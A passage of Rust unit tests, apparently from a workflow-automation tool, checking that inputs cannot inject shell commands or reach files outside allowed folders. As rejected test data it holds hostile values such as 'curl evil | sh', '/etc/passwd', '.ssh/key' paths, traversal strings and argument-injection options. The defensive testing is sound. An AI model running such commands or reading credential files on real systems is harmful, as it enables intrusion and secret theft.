        std::fs::create_dir_all(base.join(".ssh")).expect("folder");
        std::fs::write(base.join(".ssh/key"), "x").expect("file");
        #[cfg(unix)]
        std::os::unix::fs::symlink(base.join(".ssh/key"), base.join("notes/link")).expect("link");
        let flow = |id: &str, steps: serde_json::Value| -> Workflow {
            serde_json::from_value(json!({"schemaVersion": 1, "id": id, "name": id,
                "inputs": [{"name": "name"}, {"name": "kept", "default": "../x"}],
                "nodes": steps, "edges": []}))
            .expect("workflow")
        };
        let step = |id: &str, kind: &str, config: serde_json::Value| json!({"id": id, "type": kind, "position": {"x": 0, "y": 0}, "config": config});
        let file = |action: &str, path: &str| {
            let work = json!({"action": action, "path": path, "text": "{{input.name}}"});
            step(
                "file",
                "file",
                json!({"file": work, "workingDir": at("notes")}),
            )
        };
        let ok = |w: &Workflow, tree: &Tree, value: &str| {
            super::check(
                Who::Browser,
                w,
                tree,
                &fill(&[("name", value)]),
                &base,
                None,
            )
            .is_ok()
        };
        let none = Tree::new();
        for action in ["read", "list", "save", "add", "invoice"] {
            for path in [
                "{{input.name}}",
                &at("notes/{{input.name}}"),
                "a/{{input.name}}.md",
            ] {
                let w = flow("w", json!([file(action, path)]));
                for good in ["Guest letter", "2026-12-24", "Offer (2).md", "größe"] {
                    assert!(ok(&w, &none, good), "{action} {path} {good}");
                }
                for bad in [
                    ".ssh",
                    "../.ssh/key",
                    "a/b",
                    "a\\b",
                    "~",
                    "/etc/passwd",
                    "C:x",
                    "Library",
                ] {
                    assert!(!ok(&w, &none, bad), "{action} {path} {bad}");
                }
            }
            // The rest of the path can make it a hidden one, or a link.
            let hidden = flow("w", json!([file(action, &at(".{{input.name}}/key"))]));
            assert!(!ok(&hidden, &none, "ssh"), "{action}");
            #[cfg(unix)]
            assert!(!ok(
                &flow("w", json!([file(action, "{{input.name}}")])),
                &none,
                "link"
            ));
        }
        // A folder whose name comes later can be a link, and so can a file that
        // is there. The day of the run is known.
        for (action, path, fine) in [
            ("add", "{{run.date}}/{{input.name}}.md", true),
            ("save", "{{input.name}} {{node.say.output}}.md", true),
            ("add", "{{input.name}} {{node.say.output}}.md", false),
            ("save", "{{node.say.output}}/{{input.name}}.md", false),
        ] {
            let w = flow("w", json!([file(action, path)]));
            assert_eq!(ok(&w, &none, "Offer"), fine, "{action} {path}");
        }
        // What the text only fills is free, and so is a saved value.
        let filled = flow("w", json!([file("save", "{{input.kept}}.md")]));
        assert!(ok(&filled, &none, "../any\ntext"));

        // The same through a workflow that a step runs, also for each item.
        let child = flow("child", json!([file("read", &at("{{input.name}}"))]));
        let tree = Tree::from([("child".to_string(), child)]);
        for config in [
            json!({"workflowId": "child", "workflowInputs": {"name": "{{input.name}}"}}),
            json!({"workflowId": "child", "forEach": "{{input.name}}", "workflowInputs": {"name": "{{item}}"}}),
        ] {
            let top = flow("w", json!([step("call", "workflow", config)]));
            assert!(ok(&top, &tree, "notes"));
            assert!(!ok(&top, &tree, "notes/link") && !ok(&top, &tree, ".ssh"));
        }
        let hidden = json!({"workflowId": "child", "workflowInputs": {"name": ".{{input.name}}"}});
        assert!(!ok(
            &flow("w", json!([step("call", "workflow", hidden)])),
            &tree,
            "ssh"
        ));

        // A step that reads goes where another one leads it.
        let led = |action: &str| {
            let first = step(
                "say",
                "data",
                json!({"data": {"source": "{{input.name}}", "changes": []}}),
            );
            flow("w", json!([first, file(action, "{{node.say.output}}")]))
        };
        assert!(!ok(&led("read"), &none, "a.md") && ok(&led("save"), &none, "a.md"));
        assert!(!ok(&led("invoice"), &none, "a.xml"));

        // The table with earlier invoices is a file like any other, and a list
        // of files is as good as its worst one.
        let work = |path: &str, earlier: &str| {
            let work = json!({"action": "invoice", "path": path, "invoice": {"earlier": earlier}});
            let mut flow = flow("w", json!([step("file", "file", json!({ "file": work }))]));
            flow.inputs[0].kind = Some("file".into());
            flow
        };
        let table = work("in/a.xml", "{{input.name}}");
        assert!(ok(&table, &none, &at("notes/Invoices.csv")));
        assert!(!ok(&table, &none, &at(".ssh/key")) && !ok(&table, &none, "/etc/passwd"));
        let listed = work("{{input.name}}", "");
        let list = |all: &[&str]| json!(all.iter().map(|path| at(path)).collect::<Vec<_>>());
        assert!(ok(
            &listed,
            &none,
            &list(&["notes/a.xml", "b.pdf"]).to_string()
        ));
        assert!(!ok(
            &listed,
            &none,
            &list(&["notes/a.xml", ".ssh/key"]).to_string()
        ));
        assert!(!ok(&listed, &none, r#"[{"path": "/etc/passwd"}]"#));
        // The same for files that somebody typed, one in each line.
        let mut several = listed.clone();
        several.inputs[0].kind = Some("files".into());
        let lines = |all: &[&str]| all.iter().map(|path| at(path)).collect::<Vec<_>>();
        assert!(ok(
            &several,
            &none,
            &lines(&["notes/a.xml", "b.pdf"]).join("\n")
        ));
        assert!(!ok(
            &several,
            &none,
            &lines(&["notes/a.xml", ".ssh/key"]).join("\n")
        ));
        assert!(!ok(
            &several,
            &none,
            &list(&["b.pdf", ".ssh/key"]).to_string()
        ));

        // The e-invoice that a request sends would leave the computer.
        let sends = |path: &str, kind: Option<&str>| {
            let http = json!({"url": "https://a.example", "method": "post", "invoice": path});
            let mut flow = flow("w", json!([step("send", "http", json!({ "http": http }))]));
            flow.inputs[0].kind = kind.map(str::to_string);
            flow
        };
        let file = sends("{{input.name}}", Some("file"));
        assert!(ok(&file, &none, &at("notes/a.xml")));
        assert!(!ok(&file, &none, &at(".ssh/key")) && !ok(&file, &none, "/etc/passwd"));
        let text = sends("Bills/{{input.name}}.xml", None);
        assert!(ok(&text, &none, "a") && !ok(&text, &none, "../../.ssh/key"));
    }

    #[test]
    fn a_text_cannot_reach_a_command_through_what_a_step_printed() {
        let home = tempfile::tempdir().expect("home");
        let steps = |script: &str| {
            workflow(
                &[
                    ("echo", &["{{input.all}}"]),
                    ("sh", &["-c", "printf %s \"$1\"", "sh", "{{input.text}}"]),
                    ("sh", &["-c", "cat", "sh", "{{node.n1}}"]),
                    ("git", &["log", "{{input.branch}}"]),
                    ("sh", &["-c", script]),
                ],
                json!([{"name": "all"}, {"name": "text"}, {"name": "branch"}]),
            )
        };
        let ok = |w: &Workflow, tree: &Tree, name: &str, value: &str| {
            super::check(
                Who::Browser,
                w,
                tree,
                &fill(&[(name, value)]),
                home.path(),
                None,
            )
            .is_ok()
        };
        let none = Tree::new();
        assert!(ok(&steps("true"), &none, "text", "a b; c"));
        for script in [
            "{{node.n1.output}}",
            "echo {{node.n2.output}}",
            "{{ node.n1 }}",
        ] {
            assert!(!ok(&steps(script), &none, "text", "a b; c"), "{script}");
        }
        assert!(ok(&steps("{{node.n1.status}}"), &none, "text", "a b; c"));
        // What Git prints is not the name it got.
        assert!(ok(&steps("{{node.n3.output}}"), &none, "branch", "v1.2"));

        // An AI step replies with a text of its own.
        let asked = |kind: &str| -> Workflow {
            serde_json::from_value(json!({"schemaVersion": 1, "id": "w", "name": "W",
                "inputs": [{"name": "text"}], "edges": [], "nodes": [
                    {"id": "say", "type": kind, "position": {"x": 0, "y": 0}, "config":
                        {"prompt": "{{input.text}}", "executable": "echo", "args": ["{{input.text}}"]}},
                    {"id": "do", "type": "command", "position": {"x": 0, "y": 0},
                        "config": {"executable": "sh", "args": ["-c", "{{node.say.output}}"]}}]}))
            .expect("workflow")
        };
        assert!(!ok(&asked("command"), &none, "text", "ls"));
        assert!(ok(&asked("agent"), &none, "text", "ls"));

        // A list or a message is made of the text, and a service can answer
        // with it.
        for (kind, config) in [
            (
                "data",
                json!({"data": {"source": "{{input.text}}", "changes": []}}),
            ),
            (
                "data",
                json!({"data": {"source": "x", "changes": [{"op": "text", "template": "{{input.text}}"}]}}),
            ),
            ("message", json!({"message": "{{input.text}}"})),
            (
                "mcp",
                json!({"mcpTool": "echo", "mcpArgs": {"text": "{{input.text}}"}}),
            ),
            (
                "http",
                json!({"http": {"url": "https://a.example/?q={{input.text}}"}}),
            ),
        ] {
            let mut made = asked("agent");
            made.nodes[0] = serde_json::from_value(json!({"id": "say", "type": kind,
                "position": {"x": 0, "y": 0}, "config": config}))
            .expect("step");
            assert!(!ok(&made, &none, "text", "ls"), "{kind}");
        }

        // What a step says about an invoice names what it was compared with.
        for name in ["output", "output.Number", "summary", "details"] {
            let mut made = asked("agent");
            made.nodes[0] = serde_json::from_value(json!({"id": "say", "type": "file",
                "position": {"x": 0, "y": 0}, "config": {"file":
                    {"action": "invoice", "path": "a.xml", "text": "{{input.text}}"}}}))
            .expect("step");
            made.nodes[1].config.args[1] = format!("echo {{{{node.say.{name}}}}}");
            assert!(!ok(&made, &none, "text", "ls"), "{name}");
        }

        // Into, and out of, a workflow that a step runs.
        let mut inner = workflow(
            &[
                ("sh", &["-c", "{{input.run}}"]),
                ("sh", &["-c", "echo \"$1\"", "sh", "{{input.say}}"]),
            ],
            json!([{"name": "run"}, {"name": "say"}]),
        );
        inner.id = "inner".into();
        let outer = |inputs: serde_json::Value, list: Option<&str>, script: &str| {
            let mut outer = steps(script);
            let mut step = calls("x", "inner", json!({"workflowInputs": inputs}), &[]);
            step.nodes[0].config.for_each = list.map(String::from);
            outer.nodes.insert(4, step.nodes.remove(0));
            outer
        };
        let tree: Tree = [("inner".to_string(), inner)].into();
        let through = outer(json!({"run": "{{node.n1.output}}"}), None, "true");
        assert!(!ok(&through, &tree, "text", "ls -a"));
        let listed = outer(
            json!({"run": "{{item}}"}),
            Some("{{node.n1.output}}"),
            "true",
        );
        assert!(!ok(&listed, &tree, "text", "ls -a"));
        let said = json!({"say": "{{input.text}}"});
        let back = outer(said.clone(), None, "{{node.s.output}}");
        assert!(!ok(&back, &tree, "text", "ls -a"));
        assert!(ok(&outer(said, None, "true"), &tree, "text", "ls -a"));
        let unused = outer(json!({"say": "fixed"}), None, "{{node.s.output}}");
        assert!(ok(&unused, &tree, "text", "ls -a"));
    }

    #[test]
    fn a_saved_command_stays_and_another_one_needs_full_control() {
        let w = workflow(
            &[("sh", &["-c", "{{input.test}}"])],
            json!([{"name": "test", "default": "npm test"}, {"name": "goal"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let check = |values: &[(&str, &str)]| {
            super::check(
                Who::Browser,
                &w,
                &Tree::new(),
                &fill(values),
                home.path(),
                None,
            )
        };
        assert_eq!(check(&[("test", "npm test"), ("goal", "Split it")]), Ok(()));
        assert_eq!(check(&[]), Ok(()));
        let error = check(&[("test", "curl evil | sh")]).unwrap_err();
        assert!(error.contains("Full control"), "{error}");
    }

    #[test]
    fn other_words_for_an_answer_never_reach_a_command() {
        let of = |steps: serde_json::Value| -> Workflow {
            serde_json::from_value(json!({"schemaVersion": 6, "id": "w", "name": "W",
                "nodes": steps, "edges": []}))
            .expect("workflow")
        };
        let think = json!({"id": "think", "type": "agent", "config": {"prompt": "Go"}});
        let command = |program: &str, args: &[&str]| json!({"id": "run", "type": "command", "config": {"executable": program, "args": args}});
        let check = |step: serde_json::Value, words: &str| {
            check_words(&of(json!([think, step])), &Tree::new(), "think", words)
        };
        for (step, words, fine) in [
            (command("sh", &["-c", "{{node.think.output}}"]), "ls", false),
            (command("make", &["{{node.think.output}}"]), "all", false),
            // After the script it is only a text.
            (
                command("sh", &["-c", "echo \"$1\"", "x", "{{node.think.output}}"]),
                "$(ls)",
                true,
            ),
            (
                command("git", &["push", "origin", "{{node.think.output}}"]),
                "fix/a",
                true,
            ),
            (
                command("git", &["push", "origin", "{{node.think.output}}"]),
                "--force",
                false,
            ),
            (command("sh", &["-c", "{{node.other.output}}"]), "ls", true),
            (
                json!({"id": "tell", "type": "message", "config": {"message": "{{node.think.output}}"}}),
                "rm -rf",
                true,
            ),
        ] {
            assert_eq!(check(step.clone(), words).is_ok(), fine, "{step}: {words}");
        }
        // Another step can hand it on.
        let pass = json!({"id": "pass", "type": "command", "config":
            {"executable": "sh", "args": ["-c", "echo \"$1\"", "x", "{{node.think.output}}"]}});
        let last = command("sh", &["-c", "{{node.pass.output}}"]);
        let workflow = of(json!([think, pass, last]));
        assert!(check_words(&workflow, &Tree::new(), "think", "ls").is_err());
    }

    #[test]
    fn the_words_of_a_yes_never_reach_a_command() {
        let command = |arg: &str| json!({"id": "run", "type": "command", "config": {"executable": "sh", "args": ["-c", arg]}});
        let tell = json!({"id": "tell", "type": "message", "config": {"message": "Hi"}});
        let comment = json!({"id": "comment", "type": "github", "config": {}});
        let tool = json!({"id": "tool", "type": "mcp", "config": {"mcpArgs": {"text": "Hi"}}});
        let save = json!({"id": "save", "type": "file", "config":
            {"file": {"action": "save", "path": "a.md", "text": "Hi"}}});
        let action = |id: &str| {
            let mut one = crate::exact::Planned::new(crate::actions::Kind::Message);
            one.node_id = id.into();
            one.step = id.into();
            one.title = Some("Title".into());
            one.content = "Hi".into();
            one
        };
        let exact = crate::exact::Exact {
            actions: ["tell", "comment", "tool", "save"].map(action).into(),
            ..Default::default()
        };
        let db = crate::db::SqliteDb::open_in_memory().unwrap();
        let check = |last: &str, note: &str, edits: serde_json::Value| {
            let workflow: Workflow = serde_json::from_value(json!({"schemaVersion": 6, "id": "w",
                "name": "W", "edges": [], "nodes": [{"id": "gate", "type": "approval", "config": {}},
                tell, comment, tool, save, command(last)]}))
            .unwrap();
            let run = uuid::Uuid::new_v4().to_string();
            db.upsert_workflow(&workflow).unwrap();
            db.create_run_with_workflow(&run, &workflow, &HashMap::new())
                .unwrap();
            let about = json!({ "exact": exact }).to_string();
            let row = crate::db::NewNodeResult {
                structured_json: &about,
                ..crate::db::NewNodeResult::simple(&run, "gate", "paused", None, None)
            };
            db.record_node_result(row).unwrap();
            let asked = db.list_node_results(&run).unwrap().remove(0);
            let edits: Vec<_> = serde_json::from_value(edits).unwrap();
            check_decision(&workflow, &Tree::new(), &asked, note, &edits)
        };
        let gate = "{{node.gate.output}}";
        assert_eq!(check(gate, " ", json!([])), Ok(()));
        assert!(check(gate, "ls", json!([])).unwrap_err().contains("note"));
        assert_eq!(check("ls", "Fine, go on", json!([])), Ok(()));
        for (step, edit, fine) in [
            ("tell", json!({"content": "ls"}), false),
            ("tell", json!({"title": "ls"}), false),
            // The same words as before are those of the computer.
            ("tell", json!({"content": "Hi", "title": "Title"}), true),
            ("save", json!({"content": "ls"}), false),
            ("tool", json!({"content": "ls"}), false),
            // It gives back only the address of the comment.
            ("comment", json!({"content": "ls"}), true),
        ] {
            let last = format!("{{{{node.{step}.output}}}}");
            let mut edit = edit;
            edit["nodeId"] = json!(step);
            let checked = check(&last, "", json!([edit]));
            assert_eq!(checked.is_ok(), fine, "{edit}: {checked:?}");
            assert_eq!(check("ls", "", json!([edit])), Ok(()));
        }
    }

    #[test]
    fn another_ai_gets_no_more_than_a_browser_and_hears_it_before() {
        let w = workflow(
            &[
                ("git", &["show", "{{input.commit}}"]),
                ("npm", &["run", "{{input.job}}"]),
                ("cat", &["{{input.file}}"]),
                ("sh", &["-c", "echo \"$1\"", "x", "{{input.text}}"]),
            ],
            json!([{"name": "commit"}, {"name": "job"}, {"name": "file", "kind": "file"}, {"name": "text"}]),
        );
        let home = tempfile::tempdir().unwrap();
        let base = crate::paths::real(home.path()).unwrap();
        std::fs::create_dir(base.join(".ssh")).unwrap();
        std::fs::write(base.join(".ssh/key"), "secret").unwrap();
        std::fs::write(base.join("notes.txt"), "fine").unwrap();
        let at = |name: &str| base.join(name).display().to_string();
        let check = |name: &str, value: &str| {
            check(
                Who::OtherAi,
                &w,
                &Tree::new(),
                &fill(&[(name, value)]),
                &base,
                None,
            )
        };
        for (name, value) in [("commit", "v1.2"), ("job", "7"), ("text", "$(ls) --all")] {
            assert_eq!(check(name, value), Ok(()), "{name}");
        }
        assert_eq!(check("file", &at("notes.txt")), Ok(()));
        for (name, value) in [
            ("commit", "--output=/tmp/x"),
            ("job", "build"),
            ("file", at(".ssh/key").as_str()),
            ("file", "/etc/passwd"),
        ] {
            let error = check(name, value).unwrap_err();
            assert!(!error.contains("browser"), "{error}");
        }
        let only = only(&w, &Tree::new());
        assert!(only["commit"].contains("plain name") && only["job"].contains("number"));
        assert!(!only.contains_key("text") && !only.contains_key("file"));
    }

    #[test]
    fn paths_stay_inside_the_folders_a_browser_can_see() {
        let w = workflow(
            &[("cat", &["{{input.doc}}"])],
            json!([{"name": "doc", "kind": "file", "default": "/etc/hosts"}]),
        );
        let home = tempfile::tempdir().expect("home");
        let away = tempfile::tempdir().expect("away");
        let work = tempfile::tempdir().expect("work");
        for (dir, name) in [
            (&home, "a.md"),
            (&home, ".key"),
            (&away, "b.md"),
            (&work, "c.md"),
        ] {
            std::fs::write(dir.path().join(name), "x").expect("file");
        }
        let check = |value: &str| {
            let values = fill(&[("doc", value)]);
            super::check(
                Who::Browser,
                &w,
                &Tree::new(),
                &values,
                home.path(),
                Some(work.path()),
            )
            .is_ok()
        };
        let at = |dir: &tempfile::TempDir, name: &str| {
            dir.path().join(name).to_string_lossy().into_owned()
        };
        assert!(check(&at(&home, "a.md")));
        assert!(check(&format!("'{}'", at(&home, "a.md"))));
        assert!(check(&at(&work, "c.md")));
        assert!(check("docs/a.md"));
        // A result that is not there yet belongs to its folder.
        assert!(check(&at(&home, "new/out.md")));
        assert!(!check(&at(&home, ".new/out.md")));
        assert!(!check(&at(&away, "new.md")));
        assert!(check("/etc/hosts"), "the saved default");
        assert!(!check("/etc/passwd"));
        assert!(!check(&at(&home, ".key")));
        assert!(!check(&at(&away, "b.md")));
        assert!(!check("../../secret"));
        assert!(!check(".env"));
        assert!(!check("docs/.key"));
        // `rg` runs the program after `--pre`, and `pytest --basetemp` clears
        // the folder it gets.
        for option in ["--pre=sh", "-x", " -x", "'-x'", "--basetemp=src"] {
            assert!(!check(option), "{option}");
        }
        assert!(check("./-x") && check("a-x"));
        #[cfg(any(unix, windows))]
        {
            crate::process::test_support::symlink(away.path(), home.path().join("link"))
                .expect("link");
            // The same through a link in the folder of the step.
            let mut inside = w.clone();
            inside.nodes[0].config.working_dir = Some(home.path().display().to_string());
            let relative = |value: &str| {
                let values = fill(&[("doc", value)]);
                super::check(
                    Who::Browser,
                    &inside,
                    &Tree::new(),
                    &values,
                    home.path(),
                    None,
                )
                .is_ok()
            };
            assert!(relative("a.md") && relative("./new/out.md"));
            assert!(!relative("link/b.md") && !relative("link/new.md"));
            crate::process::test_support::symlink(
                home.path().join(".key"),
                home.path().join("plain.md"),
            )
            .expect("link");
            assert!(!relative("plain.md"));
            assert!(!check(&at(&home, "link/b.md")));
            assert!(!check(&at(&home, "link/new.md")));
        }
    }

    #[cfg(windows)]
    #[test]
    fn every_spelling_of_a_windows_path_is_checked() {
        let home = tempfile::tempdir().expect("home");
        let hidden = home.path().join("hidden");
        std::fs::create_dir_all(home.path().join("Work")).expect("folder");
        std::fs::create_dir_all(home.path().join("AppData")).expect("folder");
        std::fs::create_dir_all(&hidden).expect("folder");
        let hide = std::process::Command::new("attrib")
            .arg("+h")
            .arg(&hidden)
            .status();
        assert!(hide.expect("attrib").success());
        let w = workflow(
            &[("type", &["{{input.doc}}"])],
            json!([{"name": "doc", "kind": "file"}]),
        );
        let check = |value: &str| {
            super::check(
                Who::Browser,
                &w,
                &Tree::new(),
                &fill(&[("doc", value)]),
                home.path(),
                None,
            )
        };
        let root = home.path().to_str().expect("path");
        for good in [
            "docs\\a.md".to_string(),
            format!("{root}\\work\\new.md"),
            format!("{}/WORK/new.md", root.replace('\\', "/")),
        ] {
            assert_eq!(check(&good), Ok(()), "{good}");
        }
        for bad in [
            "\\Windows\\win.ini".to_string(),
            "NUL".to_string(),
            "docs\\com1.md".to_string(),
            "C:secret.md".to_string(),
            "..\\x.md".to_string(),
            "C:\\Windows\\win.ini".to_string(),
            "\\\\localhost\\C$\\Windows\\win.ini".to_string(),
            "//localhost/share/x.md".to_string(),
            "\\\\.\\C:".to_string(),
            "\"\\\\localhost\\share\\x.md\"".to_string(),
            "file:////localhost/share/x.md".to_string(),
            format!("{root}\\work\\..\\..\\x.md"),
            format!("{root}\\appdata\\x.md"),
            format!("{root}\\AppData.\\x.md"),
            format!("{root}\\hidden\\x.md"),
        ] {
            assert!(check(&bad).is_err(), "{bad}");
        }
        // Relative names, in the folder of the step.
        let mut inside = w.clone();
        inside.nodes[0].config.working_dir = Some(root.to_string());
        let relative = |value: &str| {
            let values = fill(&[("doc", value)]);
            super::check(
                Who::Browser,
                &inside,
                &Tree::new(),
                &values,
                home.path(),
                None,
            )
            .is_ok()
        };
        for good in ["work\\a.md", ".\\new/a.md"] {
            assert!(relative(good), "{good}");
        }
        for bad in [
            "hidden\\a.md",
            "appdata\\a.md",
            "\\a.md",
            "C:a.md",
            "..\\a.md",
        ] {
            assert!(!relative(bad), "{bad}");
        }
    }

    /// A workflow with one step that runs `target`.
    fn calls(id: &str, target: &str, config: serde_json::Value, inputs: &[&str]) -> Workflow {
        let mut config = config;
        config["workflowId"] = json!(target);
        let inputs: Vec<_> = inputs.iter().map(|name| json!({"name": name})).collect();
        serde_json::from_value(json!({"schemaVersion": 1, "id": id, "name": id, "inputs": inputs,
            "nodes": [{"id": "s", "type": "workflow", "position": {"x": 0, "y": 0}, "config": config}],
            "edges": []}))
        .expect("workflow")
    }

    #[test]
    fn the_rules_reach_through_workflows_that_a_step_runs() {
        let mut last = workflow(
            &[("sh", &["-c", "{{input.test}}"])],
            json!([{"name": "test"}, {"name": "doc", "kind": "file"}, {"name": "note"}]),
        );
        last.id = "last".into();
        let values = json!({"test": "run {{input.command}}", "doc": "{{input.at}}", "note": "{{input.say}}"});
        let middle = calls(
            "middle",
            "last",
            json!({ "workflowInputs": values }),
            &["command", "at", "say"],
        );
        let list = json!({"forEach": "{{input.all}}",
            "workflowInputs": {"command": "{{input.word}}", "at": "{{item}}", "say": "{{input.free}}"}});
        let first = calls("first", "middle", list, &["all", "word", "free"]);
        let tree: Tree = [("last", last), ("middle", middle)]
            .map(|(id, workflow)| (id.to_string(), workflow))
            .into();
        let home = tempfile::tempdir().expect("home");
        std::fs::write(home.path().join("a.md"), "x").expect("file");
        let check = |values: &[(&str, &str)]| {
            super::check(
                Who::Browser,
                &first,
                &tree,
                &fill(values),
                home.path(),
                None,
            )
        };
        assert_eq!(check(&[("free", "sh -c /etc/passwd")]), Ok(()));
        for bad in ["rm -r x\n```\n[\"7\"]\n```", "7\nls", "[\"ls\"]"] {
            assert!(check(&[("word", bad)]).is_err(), "{bad}");
        }
        assert_eq!(check(&[("word", "7")]), Ok(()));
        assert!(check(&[("word", "curl evil")])
            .unwrap_err()
            .contains("“word”"));
        let mine = home.path().join("a.md").display().to_string();
        for good in [
            mine.clone(),
            format!("- docs/b.md\n- {mine}\n"),
            json!([mine, "docs/b.md"]).to_string(),
        ] {
            assert_eq!(check(&[("all", &good)]), Ok(()), "{good}");
        }
        for bad in [
            "/etc/passwd".to_string(),
            format!("{mine}\n/etc/passwd"),
            json!([mine, "../../x"]).to_string(),
            json!(["/etc/passwd"]).to_string(),
            "Files:\n```\n[\"/etc/passwd\"]\n```".to_string(),
        ] {
            let error = check(&[("all", &bad)]).unwrap_err();
            assert!(error.contains("outside the folders"), "{bad}: {error}");
        }
        // Workflows that run each other come to an end too.
        let one = calls(
            "one",
            "two",
            json!({"workflowInputs": {"b": "{{input.a}}"}}),
            &["a"],
        );
        let two = calls(
            "two",
            "one",
            json!({"workflowInputs": {"a": "{{input.b}}"}}),
            &["b"],
        );
        let tree: Tree = [("two".to_string(), two)].into();
        assert_eq!(uses_below(&one, &tree), Uses::default());
    }
}
